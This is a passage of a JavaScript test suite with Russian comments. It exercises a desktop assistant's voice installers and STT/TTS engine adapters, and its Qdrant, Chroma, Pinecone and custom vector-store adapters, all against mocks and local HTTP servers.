  const sileroPreset = cat.presets.tts.find((p) => p.key === 'silero');
  assert.equal(sileroPreset.engine.model, 'latest');
  const fw = voiceLib.normalizeEngine({ type: 'faster-whisper', model: 'medium', python: 'C:/py/python.exe', siteDir: 'C:/data/site', modelPath: 'C:/data/model' }, 'stt');
  assert.equal(fw.siteDir, 'C:/data/site');
  assert.equal(fw.modelPath, 'C:/data/model');
  assert.equal(voiceLib._internal.pythonCandidates({ python: 'C:/missing/python.exe' }).includes('C:/missing/python.exe'), false);
  assert.deepEqual(voiceLib._internal.pythonCandidates({ python: 'custom-python' }), ['custom-python']);
  const sil = voiceLib.normalizeEngine({ type: 'silero', model: 'v4_ru', voice: 'xenia', torchHome: 'C:/data/torch', siteDir: 'C:/data/site' }, 'tts');
  assert.equal(sil.model, 'latest', 'Silero всегда использует последнюю версию');
  assert.equal(sil.torchHome, 'C:/data/torch');
  assert.equal(sil.siteDir, 'C:/data/site');
  for (const f of ['ferst_voice_env.py', 'pip_runner.py', 'download_whisper.py', 'faster_whisper_stt.py', 'silero_tts.py']) {
    assert.ok(fs.existsSync(path.join(ROOT, 'tools', 'voice', f)), 'нет helper-скрипта ' + f);
  }
  const fwScript = fs.readFileSync(path.join(ROOT, 'tools', 'voice', 'faster_whisper_stt.py'), 'utf8');
  const sileroScript = fs.readFileSync(path.join(ROOT, 'tools', 'voice', 'silero_tts.py'), 'utf8');
  assert.ok(fwScript.includes('sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))'), 'embedded Python: каталог скрипта в sys.path');
  assert.ok(sileroScript.includes('FERST_SILERO_FRESH') && sileroScript.includes('MODELS_YML_URL') && sileroScript.includes('resolve_latest_model'));
});

test('voice install: установка Whisper (faster-whisper) и Silero в один клик (мок-запуск)', async () => {
  const dir = tmp('voice-install');
  const waitJob = async (inst, id) => {
    for (let i = 0; i < 600; i++) {
      const j = inst.getJob(id);
      if (j && j.status !== 'running') return j;
      await new Promise((r) => setTimeout(r, 10));
    }
    throw new Error('задача установки не завершилась вовремя');
  };
  try {
    const inst = new VoiceInstaller({ dataDir: dir });
    const fakePy = path.join(dir, 'runtime', 'python.exe');
    const calls = { pip: [], tools: [], streams: [] };
    inst._resolvePython = async () => ({ cmd: 'python', preArgs: [], exe: fakePy, ver: [3, 12, 10], hasPip: false, source: 'bundled' });
    inst._ensurePip = async () => ({ type: 'wrapper', pipDir: path.join(dir, 'pip'), runner: path.join(ROOT, 'tools', 'voice', 'pip_runner.py') });
    inst._runPip = async (job, py, pip, args, env) => { calls.pip.push({ args: [...args], env: { ...env } }); return { code: 0, stdout: '', stderr: '' }; };
    inst._runPythonTool = async (job, py, script, args, opts) => {
      const name = path.basename(script);
      calls.tools.push({ name, args: [...args], env: { ...(opts && opts.env) } });
      if (name === 'download_whisper.py') {
        const outDir = args[args.indexOf('--output-dir') + 1];
        fs.mkdirSync(outDir, { recursive: true });
        fs.writeFileSync(path.join(outDir, 'model.bin'), Buffer.from('fake-model'));
        return { code: 0, stdout: 'MODEL_PATH=' + outDir + '\n', stderr: '' };
      }
      if (name === 'silero_tts.py') {
        if (args.includes('--print-latest-model')) return { code: 0, stdout: 'v5_6_ru\n', stderr: '' };
        const out = args[args.indexOf('--out') + 1];
        if (out) {
          fs.mkdirSync(path.dirname(out), { recursive: true });
          fs.writeFileSync(out, Buffer.alloc(128, 1));
        }
        return { code: 0, stdout: 'OK\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    };
    inst._runStream = async (job, cmd, args, opts) => { calls.streams.push({ cmd, args: [...args], env: { ...(opts && opts.env) } }); return { code: 0, stdout: 'faster-whisper OK 1.0.0\n', stderr: '' }; };

    // --- Whisper: выбранная модель, локальные пакеты, автонастройка и активация движка ---
    let persisted = 0;
    const ctx = {
      settings: { voice: voiceLib.normalizeVoiceConfig(undefined), voiceInput: false, voiceOutput: false },
      settingsFile: path.join(dir, 'settings.json'),
    };
    const jobW = inst.start({ ctx, target: 'whisper', model: 'base', engineId: 'my-whisper', persist: () => { persisted++; } });
    assert.equal(jobW.target, 'whisper');
    assert.equal(jobW.model, 'base');
    const doneW = await waitJob(inst, jobW.jobId);
    assert.equal(doneW.status, 'done', doneW.error || '');
    assert.equal(doneW.result.model, 'base');
    assert.equal(doneW.result.version, 'base');
    assert.ok(doneW.result.engine && doneW.result.engine.type === 'faster-whisper');
    assert.equal(doneW.result.engine.python, fakePy);
    assert.ok(doneW.result.engine.siteDir.endsWith(path.join('voice-engines', 'whisper', 'site')));
    assert.equal(doneW.result.engine.model, 'base');
    assert.ok(doneW.result.engine.modelPath.endsWith(path.join('models', 'base')));
    assert.equal(ctx.settings.voice.input.engineId, 'my-whisper');
    const wEng = ctx.settings.voice.engines.find((e) => e.id === 'my-whisper');
    assert.ok(wEng && wEng.type === 'faster-whisper' && wEng.modelPath.endsWith(path.join('models', 'base')));
    assert.equal(persisted, 1);
    assert.ok(calls.pip[0].args.includes('faster-whisper'));
    assert.ok(calls.pip[0].args.includes('av<19'), 'совместимая версия PyAV для faster-whisper');
    assert.ok(calls.pip[0].args.includes('--target'));
    assert.equal(calls.pip[0].env.FERST_VOICE_SITE, doneW.result.engine.siteDir);
    assert.ok(calls.tools.some((c) => c.name === 'download_whisper.py' && c.args.includes('--model') && c.args.includes('base')));
    assert.ok(calls.streams.some((c) => c.args.includes('-c') && String(c.args[c.args.length - 1]).includes('faster_whisper')), 'проверка импорта faster-whisper во встроенном Python');

    // --- Silero: всегда последняя версия, torch CPU + numpy, проверка синтеза и активация ---
    calls.pip.length = 0;
    calls.tools.length = 0;
    const jobS = inst.start({ ctx, target: 'silero', persist: () => { persisted++; } });
    assert.equal(jobS.target, 'silero');
    const doneS = await waitJob(inst, jobS.jobId);
    assert.equal(doneS.status, 'done', doneS.error || '');
    assert.equal(doneS.version, 'v5_6_ru');
    assert.equal(doneS.result.target, 'silero');
    assert.equal(doneS.result.version, 'v5_6_ru');
    assert.ok(doneS.result.engine && doneS.result.engine.type === 'silero');
    assert.equal(doneS.result.engine.model, 'latest');
    assert.equal(doneS.result.engine.python, fakePy);
    assert.ok(doneS.result.engine.siteDir.endsWith(path.join('voice-engines', 'silero', 'site')));
    assert.ok(doneS.result.engine.torchHome.endsWith(path.join('voice-engines', 'silero', 'torch')));
    assert.equal(ctx.settings.voice.output.engineId, 'silero-local');
    const sEng = ctx.settings.voice.engines.find((e) => e.id === 'silero-local');
    assert.ok(sEng && sEng.type === 'silero' && sEng.model === 'latest' && sEng.torchHome);
    assert.equal(persisted, 2);
    assert.ok(calls.pip.length >= 2);
    assert.ok(calls.pip[0].args.includes('torch') && calls.pip[0].args.includes('--index-url') && calls.pip[0].args.includes('https://download.pytorch.org/whl/cpu'));
    assert.ok(calls.pip[1].args.includes('numpy') && calls.pip[1].args.includes('omegaconf'), 'зависимости Silero: numpy и omegaconf');
    assert.ok(calls.tools.some((c) => c.name === 'silero_tts.py' && c.args.includes('--print-latest-model') && c.env.FERST_SILERO_FRESH === '1'));
    const verifyCall = calls.tools.find((c) => c.name === 'silero_tts.py' && c.args.includes('--out'));
    assert.ok(verifyCall && verifyCall.args.includes('latest') && verifyCall.env.TORCH_HOME === doneS.result.engine.torchHome);
    assert.throws(() => inst.start({ ctx, target: 'unknown' }), /Неизвестный движок/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('voice: движки STT/TTS — OpenAI-совместимый API, whisper.cpp server, свой HTTP и CLI-команды', async () => {
  const http = require('http');
  const seen = {};
  const srv = http.createServer(async (req, res) => {
    const chunks = [];
    for await (const c of req) chunks.push(c);
    const body = Buffer.concat(chunks);
    const u = new URL(req.url, 'http://x');
    if (u.pathname === '/v1/audio/transcriptions') {
      seen.stt = { auth: req.headers.authorization, ct: req.headers['content-type'] || '', body: body.toString('latin1') };
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ text: 'привет мир' }));
      return;
    }
    if (u.pathname === '/inference') {
      seen.ws = { ct: req.headers['content-type'] || '', body: body.toString('latin1') };
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ text: 'whisper server' }));
      return;
    }
    if (u.pathname === '/custom/stt') {
      seen.cstt = { ct: req.headers['content-type'] || '', body: body.toString('utf8') };
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ data: { transcript: 'кастом' } }));
      return;
    }
    if (u.pathname === '/v1/audio/speech') {
      seen.tts = { auth: req.headers.authorization, body: body.toString('utf8') };
      res.writeHead(200, { 'Content-Type': 'audio/mpeg' });
      res.end(Buffer.from('ID3FAKEAUDIO'));
      return;
    }
    if (u.pathname === '/tts') {
      seen.ctts = { body: body.toString('utf8') };
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ audio: 'data:audio/wav;base64,' + Buffer.from('RIFFfake').toString('base64') }));
      return;
    }
    if (u.pathname === '/fail/audio/speech') {
      res.writeHead(401, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: { message: 'bad key' } }));
      return;
    }
    res.writeHead(404); res.end('no');
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const base = 'http://127.0.0.1:' + srv.address().port;
  const dir = tmp('voice-cmd');
  try {
    const ttsScript = path.join(dir, 'fake-tts.js');
    fs.writeFileSync(ttsScript, "const fs=require('fs'); fs.writeFileSync(process.argv[3], Buffer.from('RIFF_FAKE_CMD_' + process.argv[2]));\n", 'utf8');
    const cfg = voiceLib.normalizeVoiceConfig({
      engines: [
        { id: 'stt-api', kind: 'stt', type: 'openai', baseUrl: base + '/v1', apiKey: 'sk-test', model: 'whisper-1', language: 'ru' },
        { id: 'stt-ws', kind: 'stt', type: 'whispercpp-server', baseUrl: base, path: '/inference', language: 'ru' },
        { id: 'stt-custom', kind: 'stt', type: 'http', baseUrl: base + '/custom/stt', authMode: 'none', audioField: 'file', fieldsTemplate: '{"model":"{{model}}","language":"{{lang}}"}', model: 'my-model', language: 'ru', responseField: 'data.transcript' },
        { id: 'tts-api', kind: 'tts', type: 'openai', baseUrl: base + '/v1', apiKey: 'sk-tts', model: 'tts-1', voice: 'nova', format: 'mp3' },
        { id: 'tts-custom', kind: 'tts', type: 'http', baseUrl: base + '/tts', authMode: 'none', responseType: 'json-base64', voice: 'xenia', requestTemplate: '{"text":"{{text}}","speaker":"{{voice}}","sample_rate":48000}' },
        { id: 'tts-cmd', kind: 'tts', type: 'command', command: `"${process.execPath}" "${ttsScript}" {text} {out}`, format: 'wav', timeoutMs: 30000 },
        { id: 'bad-tts', kind: 'tts', type: 'openai', baseUrl: base + '/fail/audio/speech', authMode: 'bearer', apiKey: 'oops' },
        { id: 'browser-stt', kind: 'stt', type: 'browser', name: 'Браузер' },
      ],
    });
    const audio = Buffer.from('fakeaudio');
    assert.equal(await voiceLib.transcribe(cfg, { audio, mime: 'audio/webm', engineId: 'stt-api', lang: 'ru' }), 'привет мир');
    assert.equal(seen.stt.auth, 'Bearer sk-test');
    assert.match(seen.stt.ct, /multipart\/form-data; boundary=/);
    assert.ok(seen.stt.body.includes('name="file"') && seen.stt.body.includes('whisper-1') && seen.stt.body.includes('name="language"'));
    assert.equal(await voiceLib.transcribe(cfg, { audio, mime: 'audio/wav', engineId: 'stt-ws' }), 'whisper server');
    assert.match(seen.ws.ct, /multipart\/form-data/);
    assert.equal(await voiceLib.transcribe(cfg, { audio, mime: 'audio/webm', engineId: 'stt-custom', lang: 'en' }), 'кастом');
    assert.ok(seen.cstt.body.includes('name="model"') && seen.cstt.body.includes('my-model') && seen.cstt.body.includes('name="language"'));
    const t1 = await voiceLib.synthesize(cfg, { text: 'Привет', engineId: 'tts-api' });
    assert.equal(t1.audio.toString(), 'ID3FAKEAUDIO');
    assert.equal(t1.mime, 'audio/mpeg');
    assert.equal(seen.tts.auth, 'Bearer sk-tts');
    assert.deepEqual(JSON.parse(seen.tts.body), { model: 'tts-1', input: 'Привет', voice: 'nova', response_format: 'mp3' });
    const t2 = await voiceLib.synthesize(cfg, { text: 'Привет', engineId: 'tts-custom' });
    assert.equal(t2.audio.toString(), 'RIFFfake');
    assert.equal(t2.mime, 'audio/wav');
    assert.equal(JSON.parse(seen.ctts.body).speaker, 'xenia');
    const t3 = await voiceLib.synthesize(cfg, { text: 'Проверка CLI', engineId: 'tts-cmd' });
    assert.equal(t3.audio.toString(), 'RIFF_FAKE_CMD_Проверка CLI');
    assert.equal(t3.mime, 'audio/wav');
    // Встроенный браузерный движок обрабатывается интерфейсом, а не сервером
    await assert.rejects(() => voiceLib.transcribe(cfg, { audio, mime: 'audio/webm', engineId: 'browser-stt' }), /только в интерфейсе/);
    // Ошибка HTTP-движка содержит статус и сообщение сервера
    await assert.rejects(() => voiceLib.synthesize(cfg, { text: 'x', engineId: 'bad-tts' }), /HTTP 401: bad key/);
    // testEngine делает реальный запрос и возвращает результат для интерфейса
    const testStt = await voiceLib.testEngine({ voice: cfg, kind: 'stt', engineId: 'stt-api' });
    assert.equal(testStt.ok, true);
    assert.equal(testStt.text, 'привет мир');
    const testTts = await voiceLib.testEngine({ voice: cfg, kind: 'tts', engineId: 'tts-api' });
    assert.equal(testTts.ok, true);
    assert.equal(testTts.mime, 'audio/mpeg');
    assert.ok(testTts.audioBase64 && Buffer.from(testTts.audioBase64, 'base64').toString() === 'ID3FAKEAUDIO');
    // Проверка черновика движка с пустым ключом берёт сохранённый ключ по id
    const draftTest = await voiceLib.testEngine({
      voice: cfg, kind: 'stt',
      engine: { id: 'stt-api', kind: 'stt', type: 'openai', baseUrl: base + '/v1', apiKey: '', model: 'whisper-1' },
    });
    assert.equal(draftTest.ok, true);
    assert.equal(seen.stt.auth, 'Bearer sk-test');
    // Проверка отсутствующего URL даёт понятную ошибку, а не исключение наружу
    const noUrl = await voiceLib.testEngine({ voice: cfg, kind: 'stt', engine: { id: 'new-stt', kind: 'stt', type: 'openai', baseUrl: '' } });
    assert.equal(noUrl.ok, false);
    assert.match(noUrl.error, /Не указан адрес API/);
  } finally {
    await new Promise((r) => srv.close(r));
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('voice UI: вкладка «Голос», движки Whisper/Silero, активация по фразе и голосовой ассистент', () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const core = fs.readFileSync(path.join(ROOT, 'public', 'voice-core.js'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const electronMain = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  const electronLinux = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  for (const id of [
    'data-stab="voice"', 'id="setPaneVoice"', 'id="setVoiceInput"', 'id="setVoiceOutput"',
    'id="setVoiceSttEngine"', 'id="setVoiceTtsEngine"', 'id="voiceSttFields"', 'id="voiceTtsFields"',
    'id="setVoiceWakeEnabled"', 'id="setVoiceWakePhrases"', 'id="setVoiceGreeting"', 'id="setVoiceFollowUp"',
    'id="setVoiceStopPhrases"', 'id="setVoiceBargeIn"', 'id="setVoiceAbortOnStop"',
    'id="btnVoiceSttTest"', 'id="btnVoiceTtsTest"', 'id="btnVoiceSttAdd"', 'id="btnVoiceTtsAdd"',
    'id="voiceSttPresetFields"', 'id="voiceTtsPresetFields"', 'id="voiceSttPresetFieldsTitle"', 'id="voiceTtsPresetFieldsTitle"',
    'id="voiceSttPreset"', 'id="voiceTtsPreset"', 'id="voiceSttPresetList"', 'id="voiceTtsPresetList"',
    'id="btnVoiceWake"', 'id="voiceAgentBar"', 'id="voiceAgentStatus"', 'id="btnVoiceAgentStop"', 'id="btnVoiceAgentOff"',
  ]) assert.ok(html.includes(id), 'в index.html нет ' + id);
  assert.ok(app.includes('function renderVoicePresetFields(') && app.includes('voicePresetDrafts') && app.includes('function voiceEngineFieldHtml(kind, engine, key, idPrefix'),
    'шаблоны движков должны раскрывать поля параметров до добавления');
  assert.ok(app.includes('renderVoicePresetFields(kind)') && app.includes('onPresetEdit'));
  assert.ok(app.includes('VOICE_PRESET_FALLBACK') && app.includes('function renderVoicePresetList(') && app.includes('data-voice-preset-key'));
  assert.ok(css.includes('.voice-preset-fields') && css.includes('.voice-preset-chip'), 'стили раскрытия параметров шаблона движка');
  assert.ok(html.indexOf('voice-core.js') < html.indexOf('app.js'), 'voice-core.js подключается до app.js');
  assert.ok(html.includes('Ферст привет') && html.includes('Активация по фразе'), 'в настройках есть фраза активации');
  assert.ok(app.includes('function collectVoiceSettingsUi()') && app.includes('persona, curator, voice,'));
  // Установка Whisper/Silero в один клик: кнопка, выбор модели Whisper, авто-последняя версия Silero
  assert.ok(app.includes('function voiceInstallHtml(') && app.includes('function startVoiceInstallUi(') && app.includes('function scheduleVoiceInstallPoll('));
  assert.ok(app.includes('data-voice-install="${target}"') && app.includes('Установить в один клик') && app.includes('data-voice-install-model="whisper"'));
  assert.ok(app.includes("fetch('/api/voice/install'") && app.includes("fetch('/api/voice/install/status"));
  assert.ok(app.includes('function applyVoiceInstallResult(') && app.includes('voiceInstallJobs'));
  assert.ok(app.includes('Модель Silero: <b>последняя версия</b>') && app.includes("silero: ['python', 'voice', 'language', 'sampleRate', 'timeoutMs']"));
  assert.ok(app.includes('siteDir: e.siteDir ||') && app.includes('torchHome: e.torchHome ||'));
  assert.ok(srv.includes("pathname === '/api/voice/install'") && srv.includes("pathname === '/api/voice/install/status'") && srv.includes('new voiceInstallerLib.VoiceInstaller'));
  assert.ok(css.includes('.voice-install-box') && css.includes('.voice-install-row') && css.includes('.voice-install-status'));
  assert.ok(app.includes('function speakServerChunks(') && app.includes("fetch('/api/voice/tts'"));
  assert.ok(app.includes('function createVoiceMicCapture(') && app.includes("fetch('/api/voice/transcribe?'"));
  assert.ok(app.includes("fetch('/api/voice/test'") && app.includes("fetch('/api/voice/catalog'"));
  assert.ok(app.includes('matchWakePhrase') && app.includes('matchStopPhrase') && app.includes('_greetAndListen'));
  assert.ok(app.includes('currentSpeechNorm'), 'защита от эха TTS в голосовом ассистенте');
  assert.ok(app.includes('function voiceOnAssistantFinished(') && app.includes('voiceOnAssistantFinished({'));
  assert.ok(app.includes('loadVoiceSettingsUi(set.voice)') && app.includes('onVoiceSettingsSaved(nextVoiceCfg)'));
  assert.ok(core.includes('function matchWakePhrase(') && core.includes('function matchStopPhrase(') && core.includes('function splitTextForSpeech('));
  assert.ok(srv.includes("pathname === '/api/voice/catalog'") && srv.includes("pathname === '/api/voice/transcribe'") && srv.includes("pathname === '/api/voice/tts'") && srv.includes("pathname === '/api/voice/test'"));
  assert.ok(srv.includes('mergeVoiceConfig(body.voice, settings.voice)') && srv.includes('voice: voiceLib.publicVoiceConfig(settings.voice)'));
  assert.ok(electronMain.includes('installVoicePermissions') && electronMain.includes('setPermissionRequestHandler') && electronMain.includes('backgroundThrottling: false'));
  assert.ok(electronLinux.includes('installVoicePermissions') && electronLinux.includes('backgroundThrottling: false'));
  assert.ok(css.includes('.voice-agent-bar') && css.includes('.voice-engine-fields') && css.includes('.voice-wake-btn') && css.includes('.voice-range-grid'));
});

const http = require('http');
test('vector-engine: настройки, секреты и адаптеры Qdrant/Chroma/Pinecone/custom', async () => {
  const ve = require('../src/vector-engine');
  const { embeddingsEndpoint } = require('../src/embeddings');
  assert.equal(embeddingsEndpoint('http://localhost:8080'), 'http://localhost:8080/v1/embeddings');
  assert.equal(embeddingsEndpoint('http://localhost:8080/v1'), 'http://localhost:8080/v1/embeddings');
  assert.equal(embeddingsEndpoint('https://api.example/v1/embeddings'), 'https://api.example/v1/embeddings');
  assert.equal(embeddingsEndpoint('http://localhost:11434/openai'), 'http://localhost:11434/openai/v1/embeddings');
  // Настройки по умолчанию: внешний движок выключен, встроенная память не зависит от него
  const def = ve.normalizeVectorEngineConfig(undefined);
  assert.equal(def.enabled, false);
  assert.equal(def.type, 'qdrant');
  assert.equal(def.collection, 'ferst_memory');
  assert.equal(def.syncWrites, true);
  assert.equal(def.useInSearch, true);
  // Секреты: ключ не отдаётся наружу, пустой apiKey сохраняет прежний, clearApiKey очищает
  const savedQdrant = ve.mergeVectorEngineConfig({
    enabled: true, type: 'qdrant', baseUrl: 'http://127.0.0.1:6333/', apiKey: 'sk-qdrant-secret-1234', collection: 'mem',
  }, def);
  assert.equal(savedQdrant.baseUrl, 'http://127.0.0.1:6333');
  assert.equal(savedQdrant.apiKey, 'sk-qdrant-secret-1234');
  const pub = ve.publicVectorEngineConfig(savedQdrant);
  assert.equal(pub.apiKey, '');
  assert.equal(pub.hasApiKey, true);
  assert.ok(pub.apiKeyHint.endsWith('1234'));
  assert.ok(!JSON.stringify(pub).includes('sk-qdrant-secret'));
  const kept = ve.mergeVectorEngineConfig({ apiKey: '', collection: 'mem2' }, savedQdrant);
  assert.equal(kept.apiKey, 'sk-qdrant-secret-1234');
  assert.equal(kept.collection, 'mem2');
  assert.equal(kept.enabled, true);
  const cleared = ve.mergeVectorEngineConfig({ apiKey: '', clearApiKey: true }, kept);
  assert.equal(cleared.apiKey, '');
  // Мок-серверы четырёх адаптеров
  const st = {
    qdrant: { created: false, dim: 0, points: new Map(), auth: '', filter: null },
    chroma: { created: false, docs: [], metas: [], ids: [], body: null, queryBody: null },
    pinecone: { points: new Map(), auth: '', queryBody: null },
    custom: { points: new Map(), lastSearch: null, lastDelete: null },
  };
  const readBody = async (req) => { const chunks = []; for await (const c of req) chunks.push(c); const raw = Buffer.concat(chunks).toString('utf8'); try { return raw ? JSON.parse(raw) : {}; } catch { return {}; } };
  const srv = http.createServer(async (req, res) => {
    const u = new URL(req.url, 'http://x');
    const p = u.pathname;
    const send = (code, obj) => { res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(obj)); };
    if (p === '/qdrant/collections/mem' && req.method === 'GET') return st.qdrant.created ? send(200, { result: { name: 'mem' } }) : send(404, { status: { error: 'not found' } });
    if (p === '/qdrant/collections/mem' && req.method === 'PUT') {
      const b = await readBody(req);
      st.qdrant.created = true; st.qdrant.dim = b.vectors.size; return send(200, { result: true });
    }
    if (p === '/qdrant/collections/mem/points' && req.method === 'PUT') {
      const b = await readBody(req); st.qdrant.auth = req.headers['api-key'] || '';
      for (const pt of b.points || []) st.qdrant.points.set(pt.id, pt);
      return send(200, { result: { status: 'ok' } });
    }
    if (p === '/qdrant/collections/mem/points/search' && req.method === 'POST') {
      const b = await readBody(req); st.qdrant.filter = b.filter || null;
      const list = [...st.qdrant.points.values()].map((pt, i) => ({ id: pt.id, score: 0.9 - i * 0.01, payload: pt.payload }));
      return send(200, { result: list });
    }
    if (p === '/qdrant/collections/mem/points/delete' && req.method === 'POST') {
      const b = await readBody(req); for (const id of b.points || []) st.qdrant.points.delete(id); return send(200, { result: { status: 'ok' } });
    }
    if (p === '/qdrant/collections' && req.method === 'GET') return send(200, { result: { collections: [{ name: 'mem' }] } });
    if (p === '/chroma/api/v1/heartbeat') return send(200, { ok: true });
    if (p === '/chroma/api/v1/collections/mem' && req.method === 'GET') return st.chroma.created ? send(200, { name: 'mem' }) : send(404, { error: 'not found' });
    if (p === '/chroma/api/v1/collections' && req.method === 'POST') { st.chroma.created = true; return send(200, { name: 'mem' }); }
    if (p === '/chroma/api/v1/collections/mem/upsert' && req.method === 'POST') {
      const b = await readBody(req); st.chroma.body = b; st.chroma.ids = b.ids; st.chroma.docs = b.documents; st.chroma.metas = b.metadatas; return send(200, {});
    }
    if (p === '/chroma/api/v1/collections/mem/query' && req.method === 'POST') {
      const b = await readBody(req); st.chroma.queryBody = b;
      return send(200, { ids: [st.chroma.ids], documents: [st.chroma.docs], metadatas: [st.chroma.metas], distances: [[0.15]] });
    }
    if (p === '/chroma/api/v1/collections/mem/delete' && req.method === 'POST') { const b = await readBody(req); st.chroma.ids = st.chroma.ids.filter((x) => !(b.ids || []).includes(x)); return send(200, {}); }
    if (p === '/pinecone/describe_index_stats' && req.method === 'POST') return send(200, { totalVectorCount: st.pinecone.points.size });
    if (p === '/pinecone/vectors/upsert' && req.method === 'POST') {
      const b = await readBody(req); st.pinecone.auth = req.headers['api-key'] || '';
      for (const v of b.vectors || []) st.pinecone.points.set(v.id, v); return send(200, { upsertedCount: st.pinecone.points.size });
    }
    if (p === '/pinecone/query' && req.method === 'POST') {
      const b = await readBody(req); st.pinecone.queryBody = b;
      return send(200, { matches: [...st.pinecone.points.values()].map((v) => ({ id: v.id, score: 0.8, metadata: v.metadata })) });
    }
    if (p === '/pinecone/vectors/delete' && req.method === 'POST') { const b = await readBody(req); for (const id of b.ids || []) st.pinecone.points.delete(id); return send(200, {}); }
    if (p === '/custom/upsert' && req.method === 'POST') { const b = await readBody(req); for (const pt of b.points || []) st.custom.points.set(pt.id, pt); return send(200, { ok: true }); }
    if (p === '/custom/search' && req.method === 'POST') {
      const b = await readBody(req); st.custom.lastSearch = b;
      return send(200, { results: [...st.custom.points.values()].map((pt) => ({ id: pt.id, score: 0.82, payload: pt.payload })) });
    }
    if (p === '/custom/delete' && req.method === 'POST') { const b = await readBody(req); st.custom.lastDelete = b; for (const id of b.ids || []) st.custom.points.delete(id); return send(200, { ok: true }); }
    send(404, { error: 'not found' });
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const base = 'http://127.0.0.1:' + srv.address().port;
  const fakeEmb = { available: () => true, embed: async (texts) => texts.map(() => [1, 0, 0]) };
  const item = { entity: 'fact', ref: '5', text: 'Пользователь любит кошек', payload: { kind: 'fact', file: 'memory.db', heading: 'Пользователь · любит', snippet: 'кошек', ts: 123 } };
  try {
    // Qdrant: автосоздание коллекции, ключ в api-key, фильтр по профилю
    const qCfg = ve.mergeVectorEngineConfig({ enabled: true, type: 'qdrant', baseUrl: base + '/qdrant', apiKey: 'sk-qdrant-secret-1234', collection: 'mem' }, def);
    const q = new ve.VectorEngine({ getConfig: () => ({ ...qCfg, profileId: 'p1' }), getEmbedder: () => fakeEmb });
    const qu = await q.upsert([item]);
    assert.equal(qu.upserted, 1);
    assert.equal(st.qdrant.created, true);
    assert.equal(st.qdrant.dim, 3);
    assert.equal(st.qdrant.auth, 'sk-qdrant-secret-1234');
    const qp = [...st.qdrant.points.values()][0];
    assert.equal(qp.payload.profile, 'p1');
    assert.equal(qp.payload.kind, 'fact');
    const qs = await q.search('кошки', 3);
    assert.equal(qs.length, 1);
    assert.equal(qs[0].payload.heading, 'Пользователь · любит');
    assert.ok(st.qdrant.filter && st.qdrant.filter.must.some((f) => f.key === 'profile' && f.match.value === 'p1'));
    const qt = await q.testConnection();
    assert.equal(qt.ok, true);
    await q.deletePoints([ve.pointId('p1', 'fact', '5')]);
    assert.equal(st.qdrant.points.size, 0);
    // Chroma: документы + embeddings, where по профилю; без эмбеддера — query_texts
    const cCfg = ve.mergeVectorEngineConfig({ enabled: true, type: 'chroma', baseUrl: base + '/chroma', collection: 'mem', apiPath: '/api/v1' }, def);
    const c = new ve.VectorEngine({ getConfig: () => ({ ...cCfg, profileId: 'p1' }), getEmbedder: () => fakeEmb });
    assert.equal((await c.testConnection()).ok, true);
    await c.upsert([item]);
    assert.deepEqual(st.chroma.body.embeddings, [[1, 0, 0]]);
    assert.ok(st.chroma.body.documents[0].includes('Пользователь любит кошек'));
    assert.equal(st.chroma.body.metadatas[0].profile, 'p1');
    const cs = await c.search('кошки', 2);
    assert.equal(cs.length, 1);
    assert.ok(st.chroma.queryBody.query_embeddings && st.chroma.queryBody.where);
    assert.equal(st.chroma.queryBody.where.profile.$eq, 'p1');
    const cNoEmb = new ve.VectorEngine({ getConfig: () => ({ ...cCfg, profileId: 'p1' }), getEmbedder: () => null });
    await cNoEmb.upsert([item]);
    assert.equal(st.chroma.body.embeddings, undefined);
    await cNoEmb.search('кошки', 2);
    assert.deepEqual(st.chroma.queryBody.query_texts, ['кошки']);
    // Pinecone: Api-Key и metadata
    const pCfg = ve.mergeVectorEngineConfig({ enabled: true, type: 'pinecone', baseUrl: base + '/pinecone', apiKey: 'pc-secret', collection: 'idx', namespace: 'ns1' }, def);
    const pc = new ve.VectorEngine({ getConfig: () => ({ ...pCfg, profileId: 'p1' }), getEmbedder: () => fakeEmb });
    await pc.upsert([item]);
    assert.equal(st.pinecone.auth, 'pc-secret');
    assert.equal([...st.pinecone.points.values()][0].metadata.kind, 'fact');
    const ps = await pc.search('кошки', 2);
    assert.equal(ps.length, 1);
    assert.equal(st.pinecone.queryBody.filter.profile.$eq, 'p1');
    assert.equal(st.pinecone.queryBody.namespace, 'ns1');
    assert.equal((await pc.testConnection()).ok, true);
    // Custom HTTP (INFINITY-AGENT Vector HTTP)
    const uCfg = ve.mergeVectorEngineConfig({ enabled: true, type: 'custom', baseUrl: base + '/custom', collection: 'c1', searchPath: '/search', upsertPath: '/upsert', deletePath: '/delete' }, def);
    const cu = new ve.VectorEngine({ getConfig: () => ({ ...uCfg, profileId: 'p1' }), getEmbedder: () => fakeEmb });
    await cu.upsert([item]);
    assert.equal(st.custom.points.size, 1);
    const cus = await cu.search('кошки', 2);
    assert.equal(cus.length, 1);
    assert.equal(st.custom.lastSearch.profileId, 'p1');
    assert.equal(st.custom.lastSearch.collection, 'c1');
    assert.equal((await cu.testConnection()).ok, true);
    await cu.deletePoints([ve.pointId('p1', 'fact', '5')]);
    assert.equal(st.custom.points.size, 0);
    assert.equal(st.custom.lastDelete.ids.length, 1);
    // Ошибка сети не роняет поиск: возвращается пустой список и фиксируется lastError
